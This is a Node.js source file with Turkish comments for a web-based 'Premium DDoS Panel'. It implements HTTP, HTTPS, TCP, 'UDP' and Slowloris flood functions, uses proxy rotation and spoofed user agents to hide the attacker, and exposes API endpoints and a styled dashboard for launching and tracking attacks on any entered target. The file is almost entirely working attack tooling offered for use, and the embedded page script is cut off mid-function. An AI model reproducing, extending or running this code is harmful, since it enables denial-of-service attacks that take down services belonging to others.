import express from 'express';
import { WebSocketServer } from 'ws';
import { createServer } from 'http';
import fs from 'fs';
import net from 'net';
import tls from 'tls';
import axios from 'axios';
import cluster from 'cluster';
import os from 'os';
import { HttpsProxyAgent } from 'https-proxy-agent';
import { HttpProxyAgent } from 'http-proxy-agent';
import { SocksProxyAgent } from 'socks-proxy-agent';

const app = express();
const PORT = process.env.PORT || 3000;
const NUM_CPUS = os.cpus().length;

app.use(express.json());
app.use(express.urlencoded({ extended: true }));

// ================ VERİ DEPOLAMA ================
const DATA_FILE = 'ddos_data.json';
let data = {
    proxies: [],
    history: [],
    settings: {
        maxThreads: 1000,
        defaultDuration: 60
    },
    stats: {
        totalAttacks: 0,
        totalPackets: 0,
        totalBandwidth: 0
    }
};

function loadData() {
    try {
        if (fs.existsSync(DATA_FILE)) {
            const raw = fs.readFileSync(DATA_FILE, 'utf8');
            data = { ...data, ...JSON.parse(raw) };
        }
    } catch (err) {}
}

function saveData() {
    fs.writeFileSync(DATA_FILE, JSON.stringify(data, null, 2));
}

loadData();

// ================ AKTİF SALDIRILAR ================
const activeAttacks = new Map();
let attackIdCounter = 0;

// ================ YÜKSEK HIZLI HTTP FLOOD ================
async function httpFlood(target, duration, threads) {
    const endTime = Date.now() + (duration * 1000);
    let packets = 0;
    let bandwidth = 0;
    const proxies = data.proxies || [];
    const attackId = attackIdCounter++;

    const attack = {
        id: attackId,
        target,
        method: 'HTTP-FLOOD',
        duration,
        threads,
        startTime: new Date(),
        status: 'running',
        packets: 0,
        bandwidth: 0,
        speed: 0
    };
    activeAttacks.set(attackId, attack);
    data.stats.totalAttacks++;
    saveData();

    const threadCount = Math.min(threads || 100, 1000);
    let lastUpdate = Date.now();
    let packetCount = 0;

    for (let i = 0; i < threadCount; i++) {
        setTimeout(() => {
            const interval = setInterval(async () => {
                if (Date.now() >= endTime) {
                    clearInterval(interval);
                    attack.status = 'completed';
                    attack.endTime = new Date();
                    return;
                }

                try {
                    const proxy = proxies.length > 0 ? proxies[Math.floor(Math.random() * proxies.length)] : null;
                    const config = {
                        timeout: 3000,
                        headers: {
                            'User-Agent': randomUserAgent(),
                            'Accept': '*/*',
                            'Accept-Encoding': 'gzip, deflate, br',
                            'Accept-Language': 'tr-TR,tr;q=0.9,en;q=0.8',
                            'Cache-Control': 'no-cache',
                            'Pragma': 'no-cache',
                            'Connection': 'keep-alive'
                        }
                    };

                    if (proxy) {
                        try {
                            const proxyUrl = new URL(proxy);
                            if (proxyUrl.protocol === 'socks5:') {
                                config.httpsAgent = new SocksProxyAgent(proxy);
                                config.httpAgent = new SocksProxyAgent(proxy);
                            } else if (proxyUrl.protocol === 'https:') {
                                config.httpsAgent = new HttpsProxyAgent(proxy);
                            } else {
                                config.httpAgent = new HttpProxyAgent(proxy);
                            }
                        } catch (e) {}
                    }

                    const start = Date.now();
                    await axios.get(target, config);
                    const end = Date.now();
                    
                    packets++;
                    packetCount++;
                    bandwidth += 1024;
                    
                    attack.packets = packets;
                    attack.bandwidth = bandwidth;

                } catch (e) {
                    // Hata normal, devam et
                }

                // Hız hesapla
                if (Date.now() - lastUpdate > 1000) {
                    attack.speed = packetCount;
                    packetCount = 0;
                    lastUpdate = Date.now();
                }

            }, Math.max(1, 1000 / threads));
        }, i * 1);
    }

    return attackId;
}

// ================ HTTPS FLOOD (SSL) ================
async function httpsFlood(target, duration, threads) {
    const endTime = Date.now() + (duration * 1000);
    let packets = 0;
    let bandwidth = 0;
    const attackId = attackIdCounter++;

    let host = target;
    let port = 443;
    try {
        const url = new URL(target);
        host = url.hostname;
        port = parseInt(url.port) || 443;
    } catch (e) {
        const parts = target.split(':');
        if (parts.length === 2) {
            host = parts[0];
            port = parseInt(parts[1]) || 443;
        }
    }

    const attack = {
        id: attackId,
        target: `${host}:${port}`,
        method: 'HTTPS-FLOOD',
        duration,
        threads,
        startTime: new Date(),
        status: 'running',
        packets: 0,
        bandwidth: 0,
        speed: 0
    };
    activeAttacks.set(attackId, attack);
    data.stats.totalAttacks++;
    saveData();

    const threadCount = Math.min(threads || 100, 1000);
    let lastUpdate = Date.now();
    let packetCount = 0;

    for (let i = 0; i < threadCount; i++) {
        setTimeout(() => {
            const interval = setInterval(() => {
                if (Date.now() >= endTime) {
                    clearInterval(interval);
                    attack.status = 'completed';
                    attack.endTime = new Date();
                    return;
                }

                try {
                    const socket = tls.connect(port, host, {
                        rejectUnauthorized: false,
                        timeout: 3000,
                        servername: host
                    });

                    socket.on('secureConnect', () => {
                        const request = `GET / HTTP/1.1\r\nHost: ${host}\r\nUser-Agent: ${randomUserAgent()}\r\nConnection: keep-alive\r\nAccept: */*\r\n\r\n`;
                        socket.write(request);
                        packets++;
                        packetCount++;
                        bandwidth += request.length;
                        attack.packets = packets;
                        attack.bandwidth = bandwidth;
                        setTimeout(() => socket.destroy(), 100);
                    });

                    socket.on('error', () => {});
                    socket.on('timeout', () => socket.destroy());

                } catch (e) {}

                if (Date.now() - lastUpdate > 1000) {
                    attack.speed = packetCount;
                    packetCount = 0;
                    lastUpdate = Date.now();
                }

            }, Math.max(1, 500 / threads));
        }, i * 1);
    }

    return attackId;
}

// ================ TCP FLOOD ================
async function tcpFlood(target, duration, threads) {
    const endTime = Date.now() + (duration * 1000);
    let packets = 0;
    let bandwidth = 0;
    const attackId = attackIdCounter++;

    let host = target;
    let port = 80;
    try {
        const url = new URL(target);
        host = url.hostname;
        port = parseInt(url.port) || 80;
    } catch (e) {
        const parts = target.split(':');
        if (parts.length === 2) {
            host = parts[0];
            port = parseInt(parts[1]) || 80;
        }
    }

    const attack = {
        id: attackId,
        target: `${host}:${port}`,
        method: 'TCP-FLOOD',
        duration,
        threads,
        startTime: new Date(),
        status: 'running',
        packets: 0,
        bandwidth: 0,
        speed: 0
    };
    activeAttacks.set(attackId, attack);
    data.stats.totalAttacks++;
    saveData();

    const threadCount = Math.min(threads || 100, 1000);
    let lastUpdate = Date.now();
    let packetCount = 0;

    for (let i = 0; i < threadCount; i++) {
        setTimeout(() => {
            const interval = setInterval(() => {
                if (Date.now() >= endTime) {
                    clearInterval(interval);
                    attack.status = 'completed';
                    attack.endTime = new Date();
                    return;
                }

                try {
                    const socket = net.createConnection(port, host);
                    socket.setTimeout(2000);
                    
                    socket.on('connect', () => {
                        const payload = Buffer.alloc(4096, 'A');
                        socket.write(payload);
                        packets++;
                        packetCount++;
                        bandwidth += payload.length;
                        attack.packets = packets;
                        attack.bandwidth = bandwidth;
                        setTimeout(() => socket.destroy(), 50);
                    });

                    socket.on('error', () => {});
                    socket.on('timeout', () => socket.destroy());

                } catch (e) {}

                if (Date.now() - lastUpdate > 1000) {
                    attack.speed = packetCount;
                    packetCount = 0;
                    lastUpdate = Date.now();
                }

            }, Math.max(1, 200 / threads));
        }, i * 1);
    }

    return attackId;
}

// ================ UDP FLOOD ================
async function udpFlood(target, duration, threads) {
    const endTime = Date.now() + (duration * 1000);
    let packets = 0;
    let bandwidth = 0;
    const attackId = attackIdCounter++;

    let host = target;
    let port = 80;
    try {
        const url = new URL(target);
        host = url.hostname;
        port = parseInt(url.port) || 80;
    } catch (e) {
        const parts = target.split(':');
        if (parts.length === 2) {
            host = parts[0];
            port = parseInt(parts[1]) || 80;
        }
    }

    const attack = {
        id: attackId,
        target: `${host}:${port}`,
        method: 'UDP-FLOOD',
        duration,
        threads,
        startTime: new Date(),
        status: 'running',
        packets: 0,
        bandwidth: 0,
        speed: 0
    };
    activeAttacks.set(attackId, attack);
    data.stats.totalAttacks++;
    saveData();

    const threadCount = Math.min(threads || 100, 1000);
    let lastUpdate = Date.now();
    let packetCount = 0;

    for (let i = 0; i < threadCount; i++) {
        setTimeout(() => {
            const interval = setInterval(() => {
                if (Date.now() >= endTime) {
                    clearInterval(interval);
                    attack.status = 'completed';
                    attack.endTime = new Date();
                    return;
                }

                try {
                    const socket = net.createConnection(port, host);
                    socket.setTimeout(1000);
                    
                    socket.on('connect', () => {
                        const payload = Buffer.alloc(2048, 'U');
                        socket.write(payload);
                        packets++;
                        packetCount++;
                        bandwidth += payload.length;
                        attack.packets = packets;
                        attack.bandwidth = bandwidth;
                        socket.destroy();
                    });

                    socket.on('error', () => {});

                } catch (e) {}

                if (Date.now() - lastUpdate > 1000) {
                    attack.speed = packetCount;
                    packetCount = 0;
                    lastUpdate = Date.now();
                }

            }, Math.max(1, 100 / threads));
        }, i * 1);
    }

    return attackId;
}

// ================ SLOWLORIS ================
async function slowloris(target, duration, threads) {
    const endTime = Date.now() + (duration * 1000);
    let packets = 0;
    let bandwidth = 0;
    const attackId = attackIdCounter++;

    let host = target;
    let port = 80;
    try {
        const url = new URL(target);
        host = url.hostname;
        port = parseInt(url.port) || 80;
    } catch (e) {
        const parts = target.split(':');
        if (parts.length === 2) {
            host = parts[0];
            port = parseInt(parts[1]) || 80;
        }
    }

    const attack = {
        id: attackId,
        target: `${host}:${port}`,
        method: 'SLOWLORIS',
        duration,
        threads,
        startTime: new Date(),
        status: 'running',
        packets: 0,
        bandwidth: 0,
        speed: 0
    };
    activeAttacks.set(attackId, attack);
    data.stats.totalAttacks++;
    saveData();

    const threadCount = Math.min(threads || 100, 500);
    let lastUpdate = Date.now();
    let packetCount = 0;
    const sockets = [];

    for (let i = 0; i < threadCount; i++) {
        setTimeout(() => {
            try {
                const socket = net.createConnection(port, host);
                socket.setTimeout(60000);

                socket.on('connect', () => {
                    const request = `GET / HTTP/1.1\r\nHost: ${host}\r\nUser-Agent: ${randomUserAgent()}\r\n`;
                    socket.write(request);
                    packets++;
                    packetCount++;
                    bandwidth += request.length;
                    attack.packets = packets;
                    attack.bandwidth = bandwidth;
                    sockets.push(socket);

                    const keepAlive = setInterval(() => {
                        if (Date.now() >= endTime || socket.destroyed) {
                            clearInterval(keepAlive);
                            return;
                        }
                        try {
                            const data = `X-Header: ${Math.random()}\r\n`;
                            socket.write(data);
                            bandwidth += data.length;
                            attack.bandwidth = bandwidth;
                            packets++;
                            attack.packets = packets;
                        } catch (e) {}
                    }, 10000);

                    socket.on('close', () => clearInterval(keepAlive));
                });

                socket.on('error', () => {});

            } catch (e) {}

            if (Date.now() - lastUpdate > 1000) {
                attack.speed = packetCount;
                packetCount = 0;
                lastUpdate = Date.now();
            }

        }, i * 5);
    }

    setTimeout(() => {
        sockets.forEach(s => { try { s.destroy(); } catch (e) {} });
        attack.status = 'completed';
        attack.endTime = new Date();
    }, duration * 1000 + 5000);

    return attackId;
}

// ================ RANDOM USER AGENT ================
function randomUserAgent() {
    const agents = [
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36',
        'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/121.0',
        'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Safari/605.1.15',
        'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0'
    ];
    return agents[Math.floor(Math.random() * agents.length)];
}

// ================ SALDIRI BAŞLAT ================
async function startAttack(target, method, duration, threads) {
    const methods = {
        'HTTP-FLOOD': httpFlood,
        'HTTPS-FLOOD': httpsFlood,
        'TCP-FLOOD': tcpFlood,
        'UDP-FLOOD': udpFlood,
        'SLOWLORIS': slowloris
    };

    if (!methods[method]) {
        throw new Error('Geçersiz metod!');
    }

    return await methods[method](target, duration, threads);
}

// ================ WEB SUNUCU ================
const server = createServer(app);
const wss = new WebSocketServer({ server });

server.listen(PORT, '0.0.0.0', () => {
    console.log(`🌐 Premium DDoS Panel: http://localhost:${PORT}`);
    console.log(`🔥 Tüm metodlar aktif | 1000+ Thread | Render uyumlu`);
    console.log(`📡 Proxy desteği aktif | ${NUM_CPUS} CPU çekirdeği`);
});

// ================ WEBSOCKET ================
wss.on('connection', (ws) => {
    ws.send(JSON.stringify({
        type: 'init',
        attacks: Array.from(activeAttacks.values()),
        stats: data.stats,
        proxies: data.proxies,
        history: data.history.slice(-20)
    }));

    ws.on('message', (message) => {
        try {
            const data = JSON.parse(message);
            if (data.type === 'getStatus') {
                ws.send(JSON.stringify({
                    type: 'status',
                    attacks: Array.from(activeAttacks.values()),
                    stats: data.stats
                }));
            }
        } catch (e) {}
    });
});

function broadcast(data) {
    wss.clients.forEach(client => {
        if (client.readyState === 1) {
            client.send(JSON.stringify(data));
        }
    });
}

// ================ API ENDPOINTLERİ ================

// Saldırı başlat
app.post('/api/attack', async (req, res) => {
    const { target, method, duration, threads } = req.body;

    if (!target || !method) {
        return res.json({ success: false, error: 'Target ve method gerekli!' });
    }

    try {
        const attackId = await startAttack(target, method, duration || 60, threads || 100);
        
        const historyEntry = {
            id: attackId,
            target,
            method,
            duration: duration || 60,
            threads: threads || 100,
            startTime: new Date().toISOString()
        };
        data.history.push(historyEntry);
        if (data.history.length > 50) data.history.shift();
        saveData();
        
        res.json({
            success: true,
            attackId,
            message: `Saldırı başlatıldı: ${method} -> ${target}`
        });
    } catch (error) {
        res.json({ success: false, error: error.message });
    }
});

// Saldırı durdur
app.post('/api/stop/:id', (req, res) => {
    const id = parseInt(req.params.id);
    const attack = activeAttacks.get(id);
    if (attack) {
        attack.status = 'stopped';
        attack.endTime = new Date();
        res.json({ success: true });
    } else {
        res.json({ success: false, error: 'Saldırı bulunamadı!' });
    }
});

// Tüm saldırıları durdur
app.post('/api/stop-all', (req, res) => {
    activeAttacks.forEach((attack) => {
        attack.status = 'stopped';
        attack.endTime = new Date();
    });
    res.json({ success: true });
});

// Saldırıları listele
app.get('/api/attacks', (req, res) => {
    res.json(Array.from(activeAttacks.values()));
});

// Proxy ekle
app.post('/api/proxy', (req, res) => {
    const { proxy } = req.body;
    if (!proxy) {
        return res.json({ success: false, error: 'Proxy gerekli!' });
    }
    if (!data.proxies.includes(proxy)) {
        data.proxies.push(proxy);
        saveData();
        broadcast({ type: 'proxies', proxies: data.proxies });
    }
    res.json({ success: true });
});

// Proxyleri listele
app.get('/api/proxies', (req, res) => {
    res.json({ proxies: data.proxies });
});

// Proxy sil
app.delete('/api/proxy/:index', (req, res) => {
    const index = parseInt(req.params.index);
    if (data.proxies[index]) {
        data.proxies.splice(index, 1);
        saveData();
        broadcast({ type: 'proxies', proxies: data.proxies });
        res.json({ success: true });
    } else {
        res.json({ success: false, error: 'Proxy bulunamadı!' });
    }
});

// Proxy dosyası yükle
app.post('/api/proxy-upload', (req, res) => {
    const { proxies } = req.body;
    if (!proxies || !Array.isArray(proxies)) {
        return res.json({ success: false, error: 'Proxy listesi gerekli!' });
    }
    const newProxies = proxies.filter(p => !data.proxies.includes(p));
    data.proxies = [...data.proxies, ...newProxies];
    saveData();
    broadcast({ type: 'proxies', proxies: data.proxies });
    res.json({ success: true, count: data.proxies.length });
});

// İstatistikler
app.get('/api/stats', (req, res) => {
    res.json({
        stats: data.stats,
        activeAttacks: activeAttacks.size,
        proxies: data.proxies.length,
        history: data.history.slice(-10)
    });
});

// Geçmiş
app.get('/api/history', (req, res) => {
    res.json({ history: data.history });
});

// ================ PREMIUM HTML ARAYÜZ ================
app.get('/', (req, res) => {
    res.send(`<!DOCTYPE html>
<html lang="tr">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>🔥 Premium DDoS Panel</title>
    <link href="https://fonts.googleapis.com/css2?family=Orbitron:wght@400;700;900&display=swap" rel="stylesheet">
    <style>
        *{margin:0;padding:0;box-sizing:border-box}
        body{font-family:'Orbitron',sans-serif;background:#0a0a0f;color:#00ff41;min-height:100vh;overflow-x:hidden}
        .bg-animation{position:fixed;top:0;left:0;width:100%;height:100%;background:radial-gradient(circle at 50% 50%, #0a0a1a 0%, #000000 100%);z-index:-1}
        .bg-animation::before{content:'';position:absolute;top:0;left:0;width:100%;height:100%;background:url("data:image/svg+xml,%3Csvg viewBox='0 0 400 400' xmlns='http://www.w3.org/2000/svg'%3E%3Cfilter id='noiseFilter'%3E%3CfeTurbulence type='fractalNoise' baseFrequency='0.9' numOctaves='4' stitchTiles='stitch'/%3E%3C/filter%3E%3Crect width='100%25' height='100%25' filter='url(%23noiseFilter)' opacity='0.05'/%3E%3C/svg%3E");opacity:0.3}
        .container{max-width:1400px;margin:0 auto;padding:20px;position:relative}
        .header{background:linear-gradient(135deg,#0a0a1a,#1a0030);border:1px solid #00ff4133;border-radius:20px;padding:30px;margin-bottom:30px;text-align:center;box-shadow:0 0 60px #00ff410a}
        .header h1{font-size:42px;font-weight:900;background:linear-gradient(90deg,#00ff41,#00ff88,#00ff41);background-size:300%;-webkit-background-clip:text;-webkit-text-fill-color:transparent;animation:shiny 3s linear infinite;text-shadow:none}
        @keyframes shiny{0%{background-position:0%}100%{background-position:300%}}
        .header .sub{color:#00ff4188;font-size:14px;margin-top:10px;letter-spacing:4px}
        .header .badges{display:flex;justify-content:center;gap:20px;margin-top:15px;flex-wrap:wrap}
        .badge{background:#00ff4111;border:1px solid #00ff4133;padding:8px 20px;border-radius:50px;font-size:11px;color:#00ff41aa;letter-spacing:2px}
        .badge i{color:#00ff41}
        .grid{display:grid;grid-template-columns:1fr 1fr;gap:25px}
        .card{background:linear-gradient(145deg,#0a0a1a,#050510);border:1px solid #00ff4133;border-radius:16px;padding:25px;position:relative;overflow:hidden}
        .card::before{content:'';position:absolute;top:0;left:0;width:100%;height:2px;background:linear-gradient(90deg,transparent,#00ff41,transparent)}
        .card-title{font-size:14px;font-weight:700;color:#00ff41;margin-bottom:20px;letter-spacing:3px;display:flex;align-items:center;gap:12px}
        .card-title .icon{font-size:20px}
        .form-group{margin-bottom:18px}
        label{display:block;color:#00ff4188;font-size:11px;margin-bottom:6px;letter-spacing:2px}
        input,select,textarea{width:100%;padding:14px 18px;background:#0a0a1a;border:1px solid #00ff4133;border-radius:10px;color:#00ff41;font-size:14px;font-family:'Orbitron',sans-serif;transition:all .3s}
        input:focus,select:focus{outline:none;border-color:#00ff41;box-shadow:0 0 30px #00ff4111}
        select option{background:#0a0a1a}
        .btn{padding:14px 30px;border:none;border-radius:12px;font-size:14px;font-weight:700;font-family:'Orbitron',sans-serif;cursor:pointer;transition:all .3s;text-transform:uppercase;letter-spacing:2px}
        .btn:active{transform:scale(.95)}
        .btn-danger{background:linear-gradient(135deg,#ff0040,#cc0033);color:#fff;box-shadow:0 0 40px #ff004033}
        .btn-danger:hover{box-shadow:0 0 60px #ff004066;transform:translateY(-2px)}
        .btn-success{background:linear-gradient(135deg,#00ff41,#00cc33);color:#000;box-shadow:0 0 40px #00ff4133}
        .btn-success:hover{box-shadow:0 0 60px #00ff4166;transform:translateY(-2px)}
        .btn-warning{background:linear-gradient(135deg,#ff8800,#cc6600);color:#fff}
        .btn-danger-sm{padding:8px 16px;font-size:10px;border-radius:8px}
        .btn-group{display:flex;gap:12px;flex-wrap:wrap}
        .btn-group .btn{flex:1;min-width:120px;text-align:center}
        .attack-list{max-height:400px;overflow-y:auto;padding-right:5px}
        .attack-list::-webkit-scrollbar{width:4px}
        .attack-list::-webkit-scrollbar-thumb{background:#00ff41;border-radius:2px}
        .attack-item{background:#0a0a1a;padding:15px;margin-bottom:10px;border-radius:10px;border-left:3px solid #00ff41;display:flex;justify-content:space-between;align-items:center;flex-wrap:wrap;gap:10px}
        .attack-item .info{font-size:12px;color:#00ff4188}
        .attack-item .info strong{color:#00ff41}
        .attack-item .speed{font-size:16px;color:#00ff41;font-weight:700}
        .status{font-size:10px;padding:4px 14px;border-radius:20px;letter-spacing:1px}
        .status-running{background:#00ff4111;color:#00ff41;border:1px solid #00ff4133}
        .status-completed{background:#0088ff11;color:#0088ff;border:1px solid #0088ff33}
        .status-stopped{background:#ff004011;color:#ff0040;border:1px solid #ff004033}
        .stats-grid{display:grid;grid-template-columns:repeat(4,1fr);gap:15px}
        .stat-box{background:#0a0a1a;padding:20px;border-radius:12px;text-align:center;border:1px solid #00ff4122}
        .stat-box .value{font-size:32px;font-weight:900;color:#00ff41}
        .stat-box .label{font-size:10px;color:#00ff4166;margin-top:8px;letter-spacing:2px}
        .proxy-list{max-height:150px;overflow-y:auto}
        .proxy-item{background:#0a0a1a;padding:8px 14px;margin-bottom:4px;border-radius:6px;font-size:11px;font-family:monospace;color:#00ff4188;display:flex;justify-content:space-between;border:1px solid #00ff4111}
        .proxy-item .remove{color:#ff0040;cursor:pointer;font-weight:700}
        .log-area{background:#0a0a1a;height:180px;overflow-y:auto;font-family:monospace;font-size:11px;padding:15px;border-radius:10px;border:1px solid #00ff4122;margin-top:12px}
        .log-area::-webkit-scrollbar{width:4px}
        .log-area::-webkit-scrollbar-thumb{background:#00ff41;border-radius:2px}
        .log-entry{padding:4px 0;border-bottom:1px solid #00ff4108;color:#00ff4166}
        .log-entry .time{color:#00ff4133;margin-right:12px}
        .log-entry.success{color:#00ff41}
        .log-entry.error{color:#ff0040}
        .log-entry.warning{color:#ff8800}
        .history-list{max-height:150px;overflow-y:auto}
        .history-item{background:#0a0a1a;padding:6px 12px;margin-bottom:4px;border-radius:4px;font-size:10px;color:#00ff4166;display:flex;justify-content:space-between;border-left:2px solid #00ff4133}
        @media(max-width:992px){.grid{grid-template-columns:1fr}.stats-grid{grid-template-columns:repeat(2,1fr)}}
        @media(max-width:600px){.header h1{font-size:24px}.stats-grid{grid-template-columns:1fr}.container{padding:10px}.card{padding:15px}}
        .glow-text{color:#00ff41;text-shadow:0 0 20px #00ff4122}
        .input-group{display:flex;gap:10px}
        .input-group input{flex:1}
        .input-group .btn{flex-shrink:0}
    </style>
</head>
<body>
<div class="bg-animation"></div>
<div class="container">
    <div class="header">
        <h1>⚡ PREMIUM DDoS PANEL</h1>
        <div class="sub">ULTRA HIGH SPEED • MULTI-THREAD • PROXY SUPPORT</div>
        <div class="badges">
            <span class="badge">🔥 5+ METHODS</span>
            <span class="badge">⚡ 1000+ THREADS</span>
            <span class="badge">🔒 PROXY SUPPORT</span>
            <span class="badge">📡 REAL-TIME</span>
        </div>
    </div>

    <div class="grid">
        <div>
            <div class="card">
                <div class="card-title"><span class="icon">🎯</span> ATTACK CONTROLS</div>
                <div class="form-group">
                    <label>🎯 TARGET (IP / URL)</label>
                    <input id="targetInput" placeholder="http://192.168.1.1:8080 or 192.168.1.1:80">
                </div>
                <div class="form-group">
                    <label>⚡ METHOD</label>
                    <select id="methodSelect">
                        <option value="HTTP-FLOOD">🔥 HTTP-FLOOD</option>
                        <option value="HTTPS-FLOOD">🔒 HTTPS-FLOOD (SSL)</option>
                        <option value="TCP-FLOOD">📡 TCP-FLOOD</option>
                        <option value="UDP-FLOOD">📤 UDP-FLOOD</option>
                        <option value="SLOWLORIS">🐌 SLOWLORIS</option>
                    </select>
                </div>
                <div class="form-group">
                    <label>⏱️ DURATION (SECONDS)</label>
                    <input id="durationInput" type="number" value="60" min="1" max="3600">
                </div>
                <div class="form-group">
                    <label>🧵 THREADS</label>
                    <input id="threadsInput" type="number" value="200" min="1" max="1000">
                </div>
                <button class="btn btn-danger" id="startBtn" style="width:100%;font-size:18px;padding:18px">🚀 LAUNCH ATTACK</button>
            </div>

            <div class="card">
                <div class="card-title"><span class="icon">📡</span> PROXY MANAGER</div>
                <div class="input-group" style="margin-bottom:12px">
                    <input id="proxyInput" placeholder="socks5://127.0.0.1:1080 or 127.0.0.1:8080">
                    <button class="btn btn-success btn-danger-sm" id="addProxyBtn" style="white-space:nowrap">+ ADD</button>
                </div>
                <div style="display:flex;gap:8px;flex-wrap:wrap;margin-bottom:12px">
                    <button class="btn btn-warning btn-danger-sm" id="loadProxyBtn">📂 LOAD EXAMPLE</button>
                    <span style="color:#00ff4166;font-size:10px;display:flex;align-items:center">📌 <span id="proxyCount">0</span> proxies</span>
                </div>
                <div class="proxy-list" id="proxyList"></div>
            </div>
        </div>

        <div>
            <div class="card">
                <div class="card-title"><span class="icon">📊</span> STATISTICS</div>
                <div class="stats-grid">
                    <div class="stat-box"><div class="value" id="statAttacks">0</div><div class="label">TOTAL ATTACKS</div></div>
                    <div class="stat-box"><div class="value" id="statActive">0</div><div class="label">ACTIVE</div></div>
                    <div class="stat-box"><div class="value" id="statPackets">0</div><div class="label">PACKETS</div></div>
                    <div class="stat-box"><div class="value" id="statProxies">0</div><div class="label">PROXIES</div></div>
                </div>
            </div>

            <div class="card">
                <div class="card-title"><span class="icon">⚔️</span> ACTIVE ATTACKS <span style="font-size:10px;color:#00ff4166;font-weight:400" id="attackCountLabel">(0)</span></div>
                <div style="display:flex;gap:8px;margin-bottom:12px">
                    <button class="btn btn-warning btn-danger-sm" id="stopAllBtn">⏹ STOP ALL</button>
                    <button class="btn btn-danger-sm" style="background:#00ff4111;color:#00ff41;border:1px solid #00ff4133" onclick="refreshAttacks()">🔄 REFRESH</button>
                </div>
                <div class="attack-list" id="attackList">
                    <div style="color:#00ff4133;text-align:center;padding:30px;font-size:12px">No active attacks</div>
                </div>
            </div>
        </div>
    </div>

    <div class="card" style="margin-top:25px">
        <div class="card-title"><span class="icon">📋</span> LIVE LOG</div>
        <div class="log-area" id="logArea">
            <div class="log-entry"><span class="time">[SYSTEM]</span> Premium DDoS Panel initialized</div>
        </div>
    </div>
</div>

<script>
let ws, attacks = [], dataProxies = [];

function connectWS() {
    const protocol = location.protocol === 'https:' ? 'wss:' : 'ws:';
    ws = new WebSocket(protocol + '//' + location.host);
    ws.onmessage = (e) => {
        const data = JSON.parse(e.data);
        if (data.type === 'init') {
            attacks = data.attacks || [];
            dataProxies = data.proxies || [];
            renderAttacks();
            updateStats(data.stats);
            renderProxies(dataProxies);
            renderHistory(data.history || []);
        } else if (data.type === 'status') {
            attacks = data.attacks || [];
            renderAttacks();
            updateStats(data.stats);
        } else if (data.type === 'proxies') {
            dataProxies = data.proxies || [];
            renderProxies(dataProxies);
            document.getElementById('proxyCount').textContent = dataProxies.length;
        }
    };
    ws.onclose = () => setTimeout(connectWS, 3000);
}

function addLog(msg, type = '') {
    const log = document.getElementById('logArea');
    const entry = document.createElement('div');
    entry.className = 'log-entry ' + type;
    const time = new Date().toLocaleTimeString();
    entry.innerHTML = `<span class="time">[${time}]</span> ${msg}`;
    log.appendChild(entry);
    log.scrollTop = log.scrollHeight;
}

function renderAttacks() {
    const container = document.getElementById('attackList');
    document.getElementById('attackCountLabel').textContent = '(' + attacks.filter(a => a.status === 'running').length + ')';
    
    if (attacks.length === 0) {
        container.innerHTML = '<div style="color:#00ff4133;text-align:center;padding:30px;font-size:12px">No active attacks</div>';
        return;
    }
    container.innerHTML = '';
    attacks.forEach(a => {
        const div = document.createElement('div');
        div.className = 'attack-item';
        const statusClass = a.status === 'running' ? 'status-running' : a.status === 'completed' ? 'status-completed' : 'status-stopped';
        const speed = a.speed || 0;
        div.innerHTML = `
            <div class="info">
                <strong>${a.method}</strong> → ${a.target}<br>
                <span style="font-size:10px;color:#00ff4133">Started: ${new Date(a.startTime).toLocaleTimeString()}</span>
            </div>
            <div style="display:flex;align-items:center;gap:12px;flex-wrap:wrap">
                <span class="status ${statusClass}">${a.status.toUpperCase()}</span>
                <span class="speed">⚡${speed}/s</span>
                <span style="color:#00ff4166;font-size:11px">📦 ${a.packets || 0}</span>
                ${a.status === 'running' ? `<button class="btn btn-danger btn-danger-sm" onclick="stopAttack(${a.id})">⏹</button>` : ''}
            </div>
        `;
        container.appendChild(div);
    });
}

function renderProxies(proxies) {
    const container = document.getElementById('proxyList');
    if (!proxies || proxies.length === 0) {
        container.innerHTML = '<div style="color:#00ff4133;font-size:11px;padding:8px;text-align:center">No proxies loaded</div>';
        return;
    }
    container.innerHTML = '';
    proxies.forEach((p, i) => {
        const div = document.createElement('div');
        div.className = 'proxy-item';
        div.innerHTML = `<span>${p}</span><span class="remove" onclick="deleteProxy(${i})">✕</span>`;
        container.appendChild(div);
    });
    document.getElementById('proxyCount').textContent = proxies.length;
}

function renderHistory(history) {
    const container = document.getElementById('historyList');
    if (!container) return;
    if (!history || history.length === 0) {
        container.innerHTML = '<div style="color:#00ff4133;font-size:10px;padding:5px;text-align:center">No history</div>';
        return;
    }
    container.innerHTML = '';
    history.slice().reverse().forEach(h => {
        const div = document.createElement('div');
        div.className = 'history-item';
        div.innerHTML = `<span>${h.method} → ${h.target}</span><span style="color:#00ff4133">${h.duration}s</span>`;
        container.appendChild(div);
    });
}

function updateStats(stats) {
    document.getElementById('statAttacks').textContent = stats?.totalAttacks || 0;
    document.getElementById('statActive').textContent = attacks.filter(a => a.status === 'running').length;
    document.getElementById('statPackets').textContent = (stats?.totalPackets || 0).toLocaleString();
    document.getElementById('statProxies').textContent = dataProxies.length;
}

// API Calls
document.getElementById('startBtn').onclick = async () => {
    const target = document.getElementById('targetInput').value.trim();
    const method = document.getElementById('methodSelect').value;
    const duration = parseInt(document.getElementById('durationInput').value) || 60;
    const threads = parseInt(document.getElementById('threadsInput').value) || 200;

    if (!target) {
        addLog('❌ Target required!', 'error');
        return;
    }

    addLog(`🚀 Launching ${method} attack → ${target} (${duration}s, ${threads} threads)`, '');
    
    try {
        const res = await fetch('/api/attack', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ target, method, duration, threads })
        });
        const data = await res.json();
